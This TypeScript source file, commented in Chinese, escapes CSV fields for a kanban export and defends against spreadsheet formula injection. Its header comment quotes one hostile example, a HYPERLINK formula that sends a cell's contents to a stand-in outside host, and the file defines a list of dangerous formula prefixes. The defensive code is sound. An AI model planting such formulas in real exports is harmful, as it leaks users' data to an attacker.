/**
 * CSV 导出。
 *
 * 看起来是「拼字符串」，但有三处不做对就会出事 ——
 * 而且都是**导出成功、打开才发现**的那种。
 *
 * ## 1. 公式注入（安全性问题，不只是格式问题）
 *
 * Excel / Numbers / Google Sheets 会把以 `=` `+` `-` `@` 开头的单元格
 * **当公式求值**。而标题、笔记内容都是用户可控的（还可能来自导入），
 * 于是一个叫 `=1+1` 的待办会让表格里出现 `2`，
 * 而 `=HYPERLINK("http://x/"&A1,"点我")` 这类则是真实存在的钓鱼手法。
 *
 * 处理办法是给这类字段**加一个前置单引号**：表格软件会把它当作
 * 「接下来的内容是文本」，而内容本身在界面上看不出差别。
 *
 * ## 2. BOM
 *
 * 不带 UTF-8 BOM 的 CSV 在 Excel 里会被按本地编码解析 ——
 * 中文全部变成乱码。这是「导出一次就再也不想用」的典型原因。
 *
 * ## 3. 引号与换行
 *
 * 字段里含逗号、引号、换行时必须用 `"` 包起来，且内部的 `"` 要写成 `""`。
 * 漏掉这一条的症状是**列错位**：一条含逗号的标题会让后面所有列往右串一格。
 */

/** CSV 的行结束符（RFC 4180 要求 CRLF） */
const CRLF = '\r\n';

/** UTF-8 BOM：Excel 靠它认出编码 */
const BOM = '\uFEFF';

/**
 * 可能被表格软件当作公式的开头字符。
 *
 * `\t` 与 `\r` 也在列：它们可以被用来把内容「推」到相邻单元格，
 * 从而绕过只看首字符的检查。
 */
const FORMULA_PREFIXES = ['=', '+', '-', '@', '\t', '\r'];

/**
 * 转义一个字段。
 *
 * @param value 原始值（任意文本）
 * @returns 可直接放进 CSV 的字段
 */
export function escapeCsvField(value: string): string {
  // 换行统一成空格：CSV 里的换行虽然合法，但会让「一行一条记录」
  // 在肉眼与 grep 里都失效，而看板导出的用途是给人看的
  const normalized = value.replace(/\r\n|\r|\n/g, ' ');

  // ★ 公式注入：加前置单引号
  const guarded = FORMULA_PREFIXES.some((prefix) => normalized.startsWith(prefix))
    ? `'${normalized}`
    : normalized;

  // 含分隔符/引号/空白边界时必须整体加引号
  if (/[",]/.test(guarded) || guarded !== guarded.trim()) {
    return `"${guarded.replace(/"/g, '""')}"`;
  }

  return guarded;
}

/**
 * 构造完整的 CSV 文本。
 *
 * @param rows 行（第一行通常作为表头）
 * @returns 带 BOM 的 CSV 文本
 */
export function buildCsv(rows: ReadonlyArray<ReadonlyArray<string>>): string {
  return BOM + rows.map((row) => row.map(escapeCsvField).join(',')).join(CRLF) + CRLF;
}

/**
 * 导出文件名。
 *
 * 带上日期后缀：重复导出时不会互相覆盖，也不需要在文件名里
 * 手动加版本号 —— 而 `stats.csv` 下十次的结果是无法区分的。
 *
 * @param prefix 前缀
 * @param now 当前时间
 * @returns 形如 `workbench-stats-2026-09-16.csv`
 */
export function buildCsvFileName(prefix: string, now: number = Date.now()): string {
  const date = new Date(now);
  const pad = (value: number): string => String(value).padStart(2, '0');

  return `${prefix}-${date.getFullYear()}-${pad(date.getMonth() + 1)}-${pad(date.getDate())}.csv`;
}
